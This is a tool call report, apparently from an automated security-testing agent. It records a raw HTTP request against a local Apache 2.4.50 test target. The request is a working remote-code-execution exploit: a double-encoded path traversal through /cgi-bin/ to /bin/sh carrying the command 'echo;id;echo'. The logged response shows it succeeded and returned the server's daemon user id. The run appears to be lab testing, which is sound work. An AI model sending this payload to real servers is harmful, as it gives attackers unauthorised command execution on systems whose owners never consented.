# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: rce_cgi_bin_double_encoded
- **Call ID**: 3KZ4833FEj7JOAPwn7zxGnbUO1j

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
    Host: 127.0.0.1:32809
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)

    echo;id;echo
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32809/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/bin/sh (https=false)
[info] request packet (228 bytes):
POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
Host: 127.0.0.1:32809
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Length: 12

echo;id;echo
[info] remote 127.0.0.1:32809 is open
[info] dns: 125ns, connect: 198.075µs, server: 10.792134ms, total: 20.116606ms
[info] response: HTTP/1.1 200 OK (body size: 62)
[info] request packet [size:228] saved to /home/djx/yakit-projects/temp/http-request-2294476305.txt
[info] response packet [size:152] saved to /home/djx/yakit-projects/temp/http-response-4138587585.txt
[info] response packet (152 bytes):
HTTP/1.1 200 OK
Date: Tue, 08 Dec 2026 20:46:34 GMT
Server: Apache/2.4.50 (Unix)
Content-Length: 46

uid=1(daemon) gid=1(daemon) groups=1(daemon)


``````````

## STDERR

(empty)
